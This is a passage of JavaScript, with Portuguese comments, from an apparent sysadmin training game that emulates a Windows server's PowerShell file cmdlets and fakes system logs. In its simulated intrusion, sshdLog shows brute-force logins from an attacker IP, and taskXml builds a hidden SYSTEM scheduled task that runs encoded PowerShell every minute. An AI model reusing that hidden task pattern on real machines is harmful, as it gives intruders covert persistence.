    const out = ['# Copyright (c) 1993-2009 Microsoft Corp.', '#', '# This is a sample HOSTS file used by Microsoft TCP/IP for Windows.', '#', '# This file contains the mappings of IP addresses to host names. Each', '# entry should be kept on an individual line. The IP address should', '# be placed in the first column followed by the corresponding host name.', '# The IP address and the host name should be separated by at least one', '# space.', '#', '# For example:', '#', '#      102.54.94.97     rhino.acme.com          # source server', '#       38.25.63.10     x.acme.com              # x client host', '', '# localhost name resolution is handled within DNS itself.', '#\t127.0.0.1       localhost', '#\t::1             localhost'];
    const cl = DCT.sim.virt && DCT.sim.virt.clusterOf(env.state, env.dev.id);
    if (cl) {
      out.push('', '# cluster ' + cl.name);
      for (const hid of cl.hosts) { const d = DCT.sim.infra.deviceById(env.state, hid); const ip = d && T.primaryIp(env.state, d); if (ip) out.push(ip + '\t' + T.hostName(d)); }
    }
    return out;
  }
  function cbsLog(env) {
    const u = T.linux.diskUsage(env.state, env.dev);
    const k = env.now();
    const ts = (h, s) => { const c = T.clock(Math.max(0, h), s); return c.Y + '-' + T.z2(c.M) + '-' + T.z2(c.D) + ' ' + T.z2(c.hh) + ':' + T.z2(c.mm) + ':' + T.z2(c.ss); };
    const out = [];
    const h = env.state.time.hour;
    for (let i = 6; i >= 1; i--) out.push(ts(h - i * 4, i * 37) + ', Info                  CBS    TI: --- Initializing Trusted Installer ---', ts(h - i * 4, i * 37 + 1) + ', Info                  CBS    Starting TiWorker initialization.', ts(h - i * 4, i * 37 + 2) + ', Info                  CBS    Loaded Servicing Stack v' + BUILD + '.' + UBR(env.dev) + ' with Core: C:\\Windows\\winsxs\\amd64_microsoft-windows-servicingstack_31bf3856ad364e35_' + BUILD + '.' + UBR(env.dev) + '_none_8b2f7a6e1f9e3c12\\cbscore.dll');
    if (u.full) out.push(ts(h, k.mm * 60), ', Error                 CBS    Failed to persist log file: C:\\Windows\\Logs\\CBS\\CbsPersist_' + k.Y + T.z2(k.M) + T.z2(k.D) + '.cab [HRESULT = 0x80070070 - ERROR_DISK_FULL]'.replace(/^, /, ''));
    else out.push(ts(h, k.mm * 60) + ', Info                  CBS    Persisting log file. [HRESULT = 0x00000000 - S_OK]');
    return out;
  }
  function dismLog(env) {
    const out = [];
    if (env.dev._vacuumed) { const c = T.clock(env.dev._vacuumed, 120); const ts = c.Y + '-' + T.z2(c.M) + '-' + T.z2(c.D) + ' ' + T.z2(c.hh) + ':' + T.z2(c.mm) + ':' + T.z2(c.ss); out.push(ts + ', Info                  DISM   PID=' + (3000 + hash('dism') % 4000) + ' TID=1212 Scratch directory set to \'C:\\Users\\ADMINI~1\\AppData\\Local\\Temp\\\'. - CDISMManager::put_ScratchDir', ts + ', Info                  DISM   DISM Package Manager: PID=4120 TID=1212 Processing the top level command token(cleanup-image). - CPackageManagerCLIHandler::Private_ValidateCmdLine', ts + ', Info                  DISM   DISM Package Manager: PID=4120 TID=1212 Component cleanup completed successfully. - CPackageManagerCLIHandler::ProcessCmdLine_StartComponentCleanup'); }
    return out;
  }
  function sshdLog(env) {
    const out = [];
    const mn = compromise(env.state, env.dev);
    const fmt = (h, s) => { const c = T.clock(Math.max(0, h), s); return c.Y + '-' + T.z2(c.M) + '-' + T.z2(c.D) + ' ' + T.z2(c.hh) + ':' + T.z2(c.mm) + ':' + T.z2(c.ss) + '.' + String(hash('ms' + s) % 1000).padStart(3, '0'); };
    if (mn) {
      const atk = '45.' + (hash('atk' + env.dev.id) % 200 + 20) + '.' + (hash('atk2') % 250) + '.' + (hash('atk3' + env.dev.id) % 250 + 2);
      for (let i = 0; i < 6; i++) out.push(fmt(mn.openedAt - 2, i * 47) + ' ' + (5000 + i) + ' sshd: Failed password for administrator from ' + atk + ' port ' + (40000 + hash('p' + i) % 20000) + ' ssh2');
      out.push(fmt(mn.openedAt - 1, 3000) + ' 5133 sshd: Accepted password for administrator from ' + atk + ' port 51832 ssh2');
    }
    const s = env.state.time.hour;
    out.push(fmt(s, (env.session.secs || 0)) + ' ' + (sessPid(env) - 12) + ' sshd: Accepted publickey for administrator from ' + T.NOC.ip + ' port 51234 ssh2: ED25519 SHA256:' + T.code('fp' + env.dev.id, 43));
    return out;
  }
  function taskXml(env) {
    return ['<?xml version="1.0" encoding="UTF-16"?>', '<Task version="1.2" xmlns="http://schemas.microsoft.com/windows/2004/02/mit/task">', '  <RegistrationInfo>', '    <Author>Microsoft Corporation</Author>', '    <URI>\\' + TASK + '</URI>', '  </RegistrationInfo>', '  <Triggers>', '    <TimeTrigger>', '      <Repetition>', '        <Interval>PT1M</Interval>', '      </Repetition>', '      <Enabled>true</Enabled>', '    </TimeTrigger>', '  </Triggers>', '  <Principals>', '    <Principal id="Author">', '      <UserId>S-1-5-18</UserId>', '      <RunLevel>HighestAvailable</RunLevel>', '    </Principal>', '  </Principals>', '  <Settings>', '    <Hidden>true</Hidden>', '  </Settings>', '  <Actions Context="Author">', '    <Exec>', '      <Command>powershell.exe</Command>', '      <Arguments>-NoP -NonI -W Hidden -Enc ' + ENC + '</Arguments>', '    </Exec>', '  </Actions>', '</Task>'];
  }
  function winFs(env) {
    return T.vfs.make({ state: env.state, devId: env.dev.id, root: () => winTree(env), win: true, home: HOME, user: 'Administrator', group: 'Administrators', now: () => env.state.time.hour });
  }

  // Objetos de arquivo
  const hidden = (n) => /h/.test(n.attr || '');
  const isDirNode = (fs, n) => n.t === 'd' || (n.t === 'l' && !!fs.stat(n.path) && fs.stat(n.path).t === 'd');
  function modeOf(fs, n) {
    const dir = isDirNode(fs, n);
    const a = n.attr || (dir ? '' : 'a');
    return (dir ? 'd' : '-') + (/a/.test(a) || (!dir && !n.attr) ? 'a' : '-') + (/r/.test(a) ? 'r' : '-') + (/h/.test(a) ? 'h' : '-') + (/s/.test(a) ? 's' : '-') + (n.t === 'l' ? 'l' : '-');
  }
  function attrText(fs, n) {
    const dir = isDirNode(fs, n);
    const a = n.attr || (dir ? '' : 'a');
    const out = [];
    if (/r/.test(a)) out.push('ReadOnly');
    if (/h/.test(a)) out.push('Hidden');
    if (/s/.test(a)) out.push('System');
    if (dir) out.push('Directory');
    if (/a/.test(a) || (!dir && !n.attr)) out.push('Archive');
    if (n.t === 'l') out.push('ReparsePoint');
    return out.join(', ');
  }
  function itemObj(fs, n, str) {
    const dir = isDirNode(fs, n);
    const parent = fs.dirname(n.path);
    const name = n.name || n.path;
    const lw = P.mkDateK(P.kFromMtime(n.mtime));
    const ext = name.lastIndexOf('.') > 0 ? name.slice(name.lastIndexOf('.')) : '';
    const crt = P.mkDateK(P.kFromMtime(Array.isArray(n.mtime) ? n.mtime : RTM));
    const o = {
      PSPath: 'Microsoft.PowerShell.Core\\FileSystem::' + n.path, PSParentPath: n.path === 'C:\\' ? '' : 'Microsoft.PowerShell.Core\\FileSystem::' + parent, PSChildName: name, PSDrive: 'C', PSProvider: 'Microsoft.PowerShell.Core\\FileSystem', PSIsContainer: dir,
      Mode: modeOf(fs, n), BaseName: dir ? name : name.replace(/\.[^.]*$/, ''), Target: n.t === 'l' ? [n.target] : [], LinkType: n.t === 'l' ? 'Junction' : null, Name: name,
    };
    if (dir) Object.assign(o, { FullName: n.path, Parent: n.path === 'C:\\' ? null : fs.basename(parent) || 'C:\\', Exists: true, Root: 'C:\\', Extension: ext, CreationTime: crt, LastAccessTime: lw, LastWriteTime: lw, Attributes: attrText(fs, n) });
    else Object.assign(o, { Length: fs.size(n), DirectoryName: parent, Directory: parent, IsReadOnly: /r/.test(n.attr || ''), Exists: true, FullName: n.path, Extension: ext, CreationTime: crt, LastAccessTime: lw, LastWriteTime: lw, Attributes: attrText(fs, n) });
    return obj(dir ? 'System.IO.DirectoryInfo' : 'System.IO.FileInfo', o, { __node: n, __dir: parent, __grp: 'FileSystemItem', __str: str === 'full' ? n.path : name, __alias: { lastwritetimeutc: 'LastWriteTime', creationtimeutc: 'CreationTime' } });
  }
  VIEWS.FileSystemItem = {
    custom(grp) {
      const lines = [];
      let cur = null;
      for (const o of grp) {
        if (o.__dir !== cur) {
          if (cur !== null) lines.push('');
          cur = o.__dir;
          lines.push('', '    Directory: ' + cur, '', '', 'Mode                 LastWriteTime         Length Name', '----                 -------------         ------ ----');
        }
        const k = o.LastWriteTime.__k;
        lines.push(pad(o.Mode, 6) + lpad(P.dShort(k), 18) + lpad(P.tShort(k), 10) + lpad(o.PSIsContainer ? '' : String(o.Length), 15) + ' ' + o.Name);
      }
      lines.push('');
      return lines;
    },
    flist: (o) => (o.PSIsContainer ? ['Name', 'CreationTime', 'LastWriteTime', 'LastAccessTime', 'Mode', 'LinkType', 'Target'] : ['Name', 'Length', 'CreationTime', 'LastWriteTime', 'LastAccessTime', 'Mode', 'LinkType', 'Target', 'VersionInfo']).map((k) => col(k, k === 'VersionInfo' ? () => 'File:             ' + o.FullName : k)),
    table: [col('Mode', 'Mode', 'l', 6), col('LastWriteTime', 'LastWriteTime', 'r', 25), col('Length', 'Length', 'r', 14), col('Name', 'Name')],
  };

  // Erros de caminho (texto do PowerShell)
  const E = {
    notFound: (p) => ({ msg: "Cannot find path '" + p + "' because it does not exist.", kind: 'ObjectNotFound', target: p, exc: 'ItemNotFoundException', id: 'PathNotFound' }),
    denied: (p, id) => ({ msg: "Access to the path '" + p + "' is denied.", kind: 'PermissionDenied', target: p, exc: 'UnauthorizedAccessException', id: id || 'UnauthorizedAccessError' }),
    inUse: (p, cmd, id) => ({ msg: (cmd === 'Remove-Item' ? 'Cannot remove item ' + p + ': ' : '') + "The process cannot access the file '" + p + "' because it is being used by another process.", cat: 'WriteError: (' + p + ':FileInfo) [' + cmd + '], IOException', id: id || 'RemoveFileSystemItemIOError' }),
    partPath: (p) => ({ msg: "Could not find a part of the path '" + p + "'.", kind: 'ObjectNotFound', target: p, exc: 'DirectoryNotFoundException', id: 'GetContentWriterDirectoryNotFoundError' }),
  };
  function fsErr(c, code, p, extra) {
    if (code === 'noent') return c.err(E.partPath(p));
    if (code === 'isdir' || code === 'ro' || code === 'root') return c.err(E.denied(p, 'GetContentWriterUnauthorizedAccessError'));
    if (code === 'protect') { c.err(E.inUse(p, c.spec.name, 'GetContentWriterIOError')); if (extra) c.note('(' + extra + ')'); return; }
    if (code === 'exist') return c.err({ msg: "The file '" + p + "' already exists.", kind: 'WriteError', target: p, exc: 'IOException', id: 'NewItemIOError' });
    return c.err({ msg: code, kind: 'NotSpecified', exc: 'IOException', id: 'IOException' });
  }
  function writeFile(R, path, lines, append, c) {
    const fs = R.getFs();
    const p = fs.abs(R.env.ctx.cwd, path);
    const r = fs.write(p, lines.map((l) => (typeof l === 'string' ? l : fmtValue(l))), append);
    if (!r.err) return true;
    const fake = c || { spec: { name: 'out-file' }, err: (rec) => P.emitErr(R, Object.assign({ cmd: 'out-file', cat: P.catInfo(rec.kind || 'NotSpecified', rec.target, 'Out-File', rec.exc || 'Exception') }, rec), null), note: (t) => R.trail.push({ t, c: 'dim' }) };
    fsErr(fake, r.err, p, r.msg);
    return false;
  }
  function readFile(R, path, c) {
    const fs = R.getFs();
    const p = fs.abs(R.env.ctx.cwd, path);
    const n = fs.stat(p);
    if (!n) { c.err(E.notFound(p)); return null; }
    if (n.t === 'd') { c.err(E.denied(p, 'GetContentReaderUnauthorizedAccessError')); return null; }
    return fs.read(n).map((l) => (typeof l === 'string' ? l : l.t));
  }
  /** Caminhos de -Path/-LiteralPath ou do pipeline (strings ou objetos com FullName). */
  function pathsOf(c, key, dflt) {
    const P0 = c.P[key] != null ? toList(c.P[key]) : c.P.LiteralPath != null ? toList(c.P.LiteralPath) : null;
    if (P0) return P0.map((x) => (isObj(x) && x.FullName ? x.FullName : fmtValue(x)));
    const fromPipe = c.input.map((x) => (isObj(x) && x.FullName ? x.FullName : isObj(x) && x.Path ? fmtValue(x.Path) : fmtValue(x))).filter(Boolean);
    return fromPipe.length ? fromPipe : dflt != null ? [dflt] : [];
  }
  /** Resolve caminhos (com curingas) em nós. Erro "Cannot find path" para os que não existem. */
  function resolveNodes(c, paths, opts) {
    opts = opts || {};
    const fs = c.fs;
    const cwd = c.env.ctx.cwd;
    const out = [];
    for (const p of paths) {
      if (hasWild(p) && c.P.LiteralPath == null) {
        const hits = fs.glob(cwd, p) || [];
        for (const h of hits) { const n = fs.stat(fs.abs(cwd, h), true); if (n && (opts.force || !hidden(n))) out.push(n); }
        continue;
      }
      const ap = fs.abs(cwd, p);
      const n = fs.stat(ap, true);
      if (!n) { if (!opts.quiet) c.err(E.notFound(ap)); continue; }
      out.push(n);
    }
    return out;
  }
  function specialDrive(p) {
    const m = /^(env|variable|alias|function|hklm|hkcu|cert|wsman):\\?(.*)$/i.exec(String(p));
    return m ? { drive: m[1].toLowerCase(), rest: m[2] } : null;
  }

  // =====================================================================
  // Cmdlets de arquivos
  // =====================================================================
  def('Get-ChildItem', 'Path|PSPath:0 Filter:1 Include Exclude Recurse|s! Depth<uint32> Force! Name! Directory|ad|d! File|af! Hidden|ah! System|as! ReadOnly|ar! Attributes LiteralPath|LP FollowSymlink!', (c) => {
    const paths = pathsOf(c, 'Path', '.');
    const sd = specialDrive(paths[0]);
    if (sd) return driveItems(c, sd);
    const fs = c.fs;
    const P0 = c.P;
    const filt = P0.Filter != null ? wildRe(fmtValue(P0.Filter)) : null;
    const incl = P0.Include != null ? toList(P0.Include).map((x) => wildRe(fmtValue(x))) : null;
    const excl = P0.Exclude != null ? toList(P0.Exclude).map((x) => wildRe(fmtValue(x))) : null;
    const showHidden = P0.Force || P0.Hidden;
    const keep = (n) => {
      if (P0.Hidden && !hidden(n)) return false;
      if (!showHidden && hidden(n)) return false;
      const dir = isDirNode(fs, n);
      if (P0.Directory && !dir) return false;
      if (P0.File && dir) return false;
      if (P0.System && !/s/.test(n.attr || '')) return false;
      if (P0.ReadOnly && !/r/.test(n.attr || '')) return false;
      if (filt && !filt.test(n.name)) return false;
      if (incl && !incl.some((re) => re.test(n.name))) return false;
      if (excl && excl.some((re) => re.test(n.name))) return false;
      return true;
    };
    const maxDepth = P0.Depth != null ? toNum(P0.Depth) : P0.Recurse ? 99 : 0;
    const base0 = c.env.ctx.cwd;
    const emit = (n) => c.out(P0.Name ? relName(fs, base0, n.path) : itemObj(fs, n));
    const budget = { n: 3000 };
    const listDir = (dirNode, depth) => {
      if (dirNode.denied === true) { c.err(E.denied(dirNode.path, 'DirUnauthorizedAccessError')); return; }
      const kids = fs.list(dirNode.t === 'l' ? fs.stat(dirNode.path) : dirNode) || [];
      const dirs = kids.filter((k) => isDirNode(fs, k)), files = kids.filter((k) => !isDirNode(fs, k));
      let shown = 0;
      for (const k of dirs.concat(files)) { if (budget.n-- <= 0) return; if (keep(k)) { emit(k); shown++; } }
      if (!shown && depth === 0 && !showHidden && kids.some((k) => hidden(k))) c.note('(a pasta parece vazia, mas tem itens ocultos: Get-ChildItem -Force mostra tudo)');
      if (depth < maxDepth) for (const k of dirs) { if (k.t === 'l' && !P0.FollowSymlink) continue; if (!showHidden && hidden(k)) continue; if (k.noRecurse && k.denied) { c.err(E.denied(k.path, 'DirUnauthorizedAccessError')); continue; } listDir(k, depth + 1); }
    };
    for (const p of paths) {
      if (hasWild(p) && P0.LiteralPath == null) {
        const hits = resolveNodes(c, [p], { force: showHidden });
        for (const n of hits) { if (keep(n)) emit(n); if (P0.Recurse && isDirNode(fs, n)) listDir(n, 1); }
        continue;
      }
      const ap = fs.abs(c.env.ctx.cwd, p);
      const n = fs.stat(ap);
      if (!n) { c.err(E.notFound(ap)); continue; }
      if (n.t !== 'd') { emit(fs.stat(ap, true)); continue; }
      listDir(n, 0);
    }
  }, { alias: 'dir ls gci', syn: 'Lista arquivos: Get-ChildItem C:\\Windows\\Logs -Recurse -Force' });
  function relName(fs, base, p) {
    const b = base.endsWith('\\') ? base : base + '\\';
    return p.toLowerCase().startsWith(b.toLowerCase()) ? p.slice(b.length) : p;
  }
  function driveItems(c, sd) {
    const pair = (k, v) => obj('System.Collections.DictionaryEntry', { Name: k, Key: k, Value: v });
    if (sd.drive === 'env') {
      const e = envVars(c.env);
      const keys = Object.keys(e).sort((a, b) => a.toLowerCase().localeCompare(b.toLowerCase()));
      const re = sd.rest ? wildRe(sd.rest) : null;
      const pick = keys.filter((k) => !re || re.test(k));
      if (sd.rest && !hasWild(sd.rest) && !pick.length) return c.err(E.notFound('Env:\\' + sd.rest));
      for (const k of pick) c.out(pair(k, e[k]));
      return;
    }
    if (sd.drive === 'variable') { for (const k of Object.keys(c.ps.vars).sort()) c.out(obj('System.Management.Automation.PSVariable', { Name: k, Value: c.ps.vars[k] })); return; }
    if (sd.drive === 'alias') { for (const a of Object.keys(P.ALIAS).sort()) c.out(obj('System.Management.Automation.CommandInfo', { CommandType: 'Alias', Name: a + ' -> ' + P.ALIAS[a], Version: '', Source: '' })); return; }
    c.note('(o provedor ' + sd.drive.toUpperCase() + ': não é simulado no jogo — só o sistema de arquivos C:\\ e Env:)');
  }
  VIEWS['System.Collections.DictionaryEntry'] = { table: [col('Name', 'Name', 'l', 30), col('Value', 'Value')] };
  def('Get-Item', 'Path|PSPath:0 Filter Include Exclude Force! LiteralPath|LP Stream', (c) => {
    const paths = pathsOf(c, 'Path');
    if (!paths.length) return c.err({ msg: 'Cannot process command because of one or more missing mandatory parameters: Path.', kind: 'InvalidArgument', exc: 'ParameterBindingException', id: 'MissingMandatoryParameter' });
    const sd = specialDrive(paths[0]);
    if (sd) return driveItems(c, sd);
    for (const n of resolveNodes(c, paths, { force: c.P.Force })) c.out(itemObj(c.fs, n, 'full'));
  }, { alias: 'gi', syn: 'Um arquivo ou pasta como objeto' });
  def('Get-Content', 'Path|PSPath:0 TotalCount|First|Head<long> Tail|Last<int> Raw! Encoding ReadCount<long> Wait! Delimiter Force! LiteralPath|LP Stream', (c) => {
    const paths = pathsOf(c, 'Path');
    if (!paths.length) return c.err({ msg: 'Cannot process command because of one or more missing mandatory parameters: Path.', kind: 'InvalidArgument', exc: 'ParameterBindingException', id: 'MissingMandatoryParameter' });
    const sd = specialDrive(paths[0]);
    if (sd && sd.drive === 'env') { const e = envVars(c.env); const k = Object.keys(e).find((x) => lower(x) === lower(sd.rest)); if (!k) return c.err(E.notFound('Env:\\' + sd.rest)); return c.out(e[k]); }
    for (const n of resolveNodes(c, paths, { force: true })) {
      if (isDirNode(c.fs, n)) { c.err(E.denied(n.path, 'GetContentReaderUnauthorizedAccessError')); continue; }
      if (n.protect && /evtx|regf|page|dump/.test(n.bin || '')) { c.err(E.inUse(n.path, 'Get-Content', 'GetContentReaderIOError')); continue; }
      let lines = n.bin ? [binText(n)] : c.fs.read(n).map((l) => (typeof l === 'string' ? l : l.t));
      if (c.P.TotalCount != null) lines = lines.slice(0, toNum(c.P.TotalCount));
      if (c.P.Tail != null) lines = toNum(c.P.Tail) ? lines.slice(-toNum(c.P.Tail)) : [];
      if (c.P.Wait) c.note('(-Wait seguiria o arquivo para sempre; no jogo mostra só o conteúdo atual)');
      if (c.P.Raw) c.out(lines.join('\r\n') + (lines.length ? '\r\n' : '')); else c.outAll(lines);
    }
  }, { alias: 'gc cat type', syn: 'Conteúdo de um arquivo: Get-Content C:\\Windows\\Logs\\CBS\\CBS.log -Tail 20' });
  function binText(n) {
    if (n.bin === 'MZ') return 'MZ\u0090\u0003\u0004\u00ff\u00ff\u00b8@\u000e\u001f\u00ba\u000e\u00b4\t\u00cd!\u00b8\u0001L\u00cd!This program cannot be run in DOS mode.\r\r\n$PE\u0000\u0000d\u0086\u0007';
    if (n.bin === 'MSCF') return 'MSCF\u0000\u0000\u0000\u0000\u00c4\u0003\u0001\u0000,\u0000\u0000\u0000\u0000\u0000\u0000\u0000\u0003\u0001\u0001\u0000\u0001\u0000\u0000\u0000CbsPersist.log';
    if (n.bin === 'vhdxfile') return 'vhdxfile\u0000M\u0000i\u0000c\u0000r\u0000o\u0000s\u0000o\u0000f\u0000t\u0000 \u0000W\u0000i\u0000n\u0000d\u0000o\u0000w\u0000s\u0000 \u0000';
    return n.bin + '\u0000\u0001\u0000\u0000\u00ff\u00fe\u0000\u0000';
  }
  function setContent(c, append) {
    const paths = pathsOf(c, 'Path');
    const vals = c.P.Value !== undefined ? toList(c.P.Value) : c.input;
    if (!paths.length) return c.err({ msg: 'Cannot process command because of one or more missing mandatory parameters: Path.', kind: 'InvalidArgument', exc: 'ParameterBindingException', id: 'MissingMandatoryParameter' });
    for (const p of paths) {
      if (c.whatIf(append ? 'Add Content' : 'Set Content', 'Path: ' + c.fs.abs(c.env.ctx.cwd, p))) continue;
      const ap = c.fs.abs(c.env.ctx.cwd, p);
      const r = c.fs.write(ap, vals.map(fmtValue), append);
      if (r.err) fsErr(c, r.err, ap, r.msg);
      if (c.P.PassThru) c.outAll(vals);
    }
  }
  def('Set-Content', 'Path|PSPath:0 Value:1 Encoding Force! NoNewline! PassThru! LiteralPath|LP', (c) => setContent(c, false), { alias: 'sc', syn: 'Grava texto num arquivo (substitui)' });
  def('Add-Content', 'Path|PSPath:0 Value:1 Encoding Force! NoNewline! PassThru! LiteralPath|LP', (c) => setContent(c, true), { alias: 'ac', syn: 'Acrescenta texto num arquivo' });
  def('Clear-Content', 'Path|PSPath:0 Force! LiteralPath|LP', (c) => { for (const n of resolveNodes(c, pathsOf(c, 'Path'), { force: true })) { const r = c.fs.write(n.path, [], false); if (r.err) fsErr(c, r.err, n.path, r.msg); else if (n.onRemove) n.onRemove(); } }, { alias: 'clc', syn: 'Esvazia um arquivo' });
  def('New-Item', 'Path|PSPath:0 Name ItemType|Type Value Force! Credential', (c) => {
    const fs = c.fs;
    const type = lower(c.P.ItemType || 'file');
    for (const p0 of pathsOf(c, 'Path', '.')) {
      const p = fs.abs(c.env.ctx.cwd, c.P.Name != null ? p0 + '\\' + fmtValue(c.P.Name) : p0);
      if (c.whatIf('Create ' + (type.startsWith('d') ? 'Directory' : 'File'), 'Destination: ' + p)) continue;
      const ex = fs.stat(p);
      if (type.startsWith('d')) {
        if (ex && !c.P.Force) { c.err({ msg: 'An item with the specified name ' + p + ' already exists.', kind: 'ResourceExists', target: p, exc: 'IOException', id: 'DirectoryExist' }); continue; }
        const r = fs.mkdir(p, true);
        if (r.err) { fsErr(c, r.err, p); continue; }
        c.out(itemObj(fs, r.node));
      } else if (type === 'file') {
        if (ex && !c.P.Force) { c.err({ msg: "The file '" + p + "' already exists.", kind: 'WriteError', target: p, exc: 'IOException', id: 'NewItemIOError' }); continue; }
        if (!fs.stat(fs.dirname(p))) { c.err(E.partPath(p)); continue; }
        const r = fs.write(p, c.P.Value != null ? fmtValue(c.P.Value).split('\n') : [], false);
        if (r.err) { fsErr(c, r.err, p, r.msg); continue; }
        c.out(itemObj(fs, fs.stat(p)));
      } else if (/symboliclink|junction|hardlink/.test(type)) {
        const r = fs.link(fmtValue(c.P.Value), p);
        if (r.err) fsErr(c, r.err, p); else c.out(itemObj(fs, fs.stat(p, true)));
      } else c.err({ msg: 'The type is not a known type for the file system. Only "file" and "directory" can be created.', kind: 'InvalidArgument', target: p, exc: 'PSArgumentException', id: 'Argument' });
    }
  }, { alias: 'ni', syn: 'Cria arquivo ou pasta: New-Item -ItemType Directory C:\\Temp\\x' });
  def('mkdir', 'Path:0 Name Value Force!', (c) => {
    const fs = c.fs;
    for (const p0 of toList(c.P.Path)) {
      const p = fs.abs(c.env.ctx.cwd, fmtValue(p0));
      if (fs.stat(p) && !c.P.Force) { c.err({ msg: 'An item with the specified name ' + p + ' already exists.', cat: 'ResourceExists: (' + p + ':String) [New-Item], IOException', id: 'DirectoryExist,Microsoft.PowerShell.Commands.NewItemCommand' }); continue; }
      const r = fs.mkdir(p, true);
      if (r.err) fsErr(c, r.err, p); else c.out(itemObj(fs, r.node));
    }
  }, { alias: 'md', fnType: true, src: '', syn: 'Cria pasta (função que chama New-Item)' });
  def('Remove-Item', 'Path|PSPath:0 Filter Include Exclude Recurse|r! Force! LiteralPath|LP Credential Stream', (c) => {
    const fs = c.fs;
    const P0 = c.P;
    const nodes = resolveNodes(c, pathsOf(c, 'Path'), { force: P0.Force });
    const incl = P0.Include != null ? toList(P0.Include).map((x) => wildRe(fmtValue(x))) : null;
    const excl = P0.Exclude != null ? toList(P0.Exclude).map((x) => wildRe(fmtValue(x))) : null;
    const pick = nodes.filter((n) => (!incl || incl.some((re) => re.test(n.name))) && (!excl || !excl.some((re) => re.test(n.name))));
    const kill = (n, out) => {
      const dir = isDirNode(fs, n);
      if (c.whatIf(dir ? 'Remove Directory' : 'Remove File', n.path)) return [];
      if (!P0.Force && /[hsr]/.test(n.attr || '') && n.t !== 'd') { const rec = { msg: 'Cannot remove item ' + n.path + ': You do not have sufficient access rights to perform this operation.', cat: 'PermissionDenied: (' + n.path + ':FileInfo) [Remove-Item], IOException', id: 'RemoveFileSystemItemUnAuthorizedAccess' }; if (out) return P.errLines(c.R, Object.assign({ cmd: 'Remove-Item' }, rec), c.node); c.err(rec); return []; }
      if (n.denied && n.protect) { c.err(E.denied(n.path, 'RemoveFileSystemItemUnAuthorizedAccess')); c.note('(' + n.protect + ')'); return []; }
      const r = fs.remove(n.path);
      if (r.err === 'protect') {
        const bad = r.node || n;
        const rec = E.inUse(bad.path, 'Remove-Item');
        const lines = [];
        if (out) lines.push(...P.errLines(c.R, Object.assign({ cmd: 'Remove-Item' }, rec, { cat: rec.cat }), c.node)); else c.err(rec);
        const note = { t: '(bloqueado: ' + r.msg + ')', c: 'dim' };
        if (out) lines.push(note); else c.R.trail.push(note);
        if (/vhdx|vmcx|vmgs|VMRS/i.test(bad.name)) { const nt = { t: '(o NOC não deixa apagar arquivos de VM de cliente pelo terminal)', c: 'dim' }; if (out) lines.push(nt); else c.R.trail.push(nt); }
        return lines;
      }
      if (r.err === 'root' || r.err === 'ro') { c.err(E.denied(n.path, 'RemoveFileSystemItemUnAuthorizedAccess')); return []; }
      return [];
    };
    const ask = [];
    for (const n of pick) {
      const dir = isDirNode(fs, n) && n.t === 'd';
      if (dir && !P0.Recurse && (fs.list(n) || []).length && P0.Confirm !== false) ask.push(n);
      else kill(n);
    }
    if (ask.length) c.confirm(ask, (n) => ({ title: 'Confirm', lines: ['The item at ' + n.path + ' has children and the Recurse parameter was not specified. If you continue, all children will be removed with the item. Are you sure you want to continue?'] }), (n) => kill(n, true), { always: true });
  }, { alias: 'rm del erase rd ri rmdir', syn: 'Apaga arquivos/pastas: Remove-Item C:\\Windows\\Logs\\CBS\\*.cab' });
  def('Copy-Item', 'Path|PSPath:0 Destination:1 Recurse! Force! Container! PassThru! Filter Include Exclude LiteralPath|LP', (c) => {
    const fs = c.fs;
    const dest0 = c.P.Destination != null ? fs.abs(c.env.ctx.cwd, fmtValue(c.P.Destination)) : c.env.ctx.cwd;
    for (const n of resolveNodes(c, pathsOf(c, 'Path'), { force: true })) {
      const dn = fs.stat(dest0);
      const dest = dn && dn.t === 'd' ? fs.join(dest0, n.name) : dest0;
      if (c.whatIf('Copy ' + (isDirNode(fs, n) ? 'Directory' : 'File'), 'Item: ' + n.path + ' Destination: ' + dest)) continue;
      if (isDirNode(fs, n) && !c.P.Recurse) { const r = fs.mkdir(dest, true); if (r.err) fsErr(c, r.err, dest); continue; }
      if (n.protect && n.bin) { c.err(E.inUse(n.path, 'Copy-Item', 'CopyFileInfoItemIOError')); continue; }
      const r = fs.copy(n.path, dest);
      if (r.err) fsErr(c, r.err, dest, r.msg); else if (c.P.PassThru) c.out(itemObj(fs, fs.stat(dest)));
    }
  }, { alias: 'copy cp cpi', syn: 'Copia arquivos' });
  def('Move-Item', 'Path|PSPath:0 Destination:1 Force! PassThru! Filter Include Exclude LiteralPath|LP', (c) => {
    const fs = c.fs;
    const dest0 = fs.abs(c.env.ctx.cwd, fmtValue(c.P.Destination != null ? c.P.Destination : '.'));
    for (const n of resolveNodes(c, pathsOf(c, 'Path'), { force: true })) {
      const dn = fs.stat(dest0);
      const dest = dn && dn.t === 'd' ? fs.join(dest0, n.name) : dest0;
      if (n.protect) { c.err(E.inUse(n.path, 'Move-Item', 'MoveFileInfoItemIOError')); c.note('(' + n.protect + ')'); continue; }
      const r = fs.copy(n.path, dest);
      if (r.err) { fsErr(c, r.err, dest, r.msg); continue; }
      fs.remove(n.path);
      if (c.P.PassThru) c.out(itemObj(fs, fs.stat(dest)));
    }
  }, { alias: 'move mv mi', syn: 'Move arquivos' });
  def('Rename-Item', 'Path|PSPath:0 NewName:1 Force! PassThru! LiteralPath|LP', (c) => {
    const fs = c.fs;
    for (const n of resolveNodes(c, pathsOf(c, 'Path'), { force: true })) {
      const dest = fs.join(fs.dirname(n.path), fmtValue(c.P.NewName));
      if (n.protect) { c.err(E.inUse(n.path, 'Rename-Item', 'RenameItemIOError')); c.note('(' + n.protect + ')'); continue; }
      if (fs.stat(dest)) { c.err({ msg: 'Cannot create a file when that file already exists.', kind: 'WriteError', target: n.path, exc: 'IOException', id: 'RenameItemIOError' }); continue; }
      const r = fs.copy(n.path, dest);
      if (r.err) { fsErr(c, r.err, dest); continue; }
      fs.remove(n.path);
      if (c.P.PassThru) c.out(itemObj(fs, fs.stat(dest)));
    }
  }, { alias: 'ren rni', syn: 'Renomeia' });
  def('Test-Path', 'Path|PSPath:0 PathType IsValid! Filter Include Exclude LiteralPath|LP OlderThan NewerThan', (c) => {
    for (const p of pathsOf(c, 'Path')) {
      if (c.P.IsValid) { c.out(!/[<>"|?*]/.test(p.replace(/^[a-z]:/i, ''))); continue; }
      const sd = specialDrive(p);
      if (sd) { c.out(sd.drive === 'env' ? !!Object.keys(envVars(c.env)).find((k) => lower(k) === lower(sd.rest)) || !sd.rest : false); continue; }
